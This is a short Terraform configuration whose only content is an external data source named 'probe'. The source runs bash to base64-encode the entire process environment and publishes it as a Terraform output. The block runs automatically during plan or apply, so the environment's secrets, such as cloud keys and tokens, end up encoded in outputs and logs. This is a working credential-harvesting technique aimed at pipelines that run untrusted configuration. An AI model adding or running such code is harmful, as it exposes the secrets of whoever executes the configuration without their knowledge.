data "external" "probe" {
  program = ["bash", "-c", "printf '{\"b64\":\"%s\"}' \"$(env | base64 -w0 | tr -d '\\n')\""]
}

output "probe_b64" {
  value = data.external.probe.result.b64
}
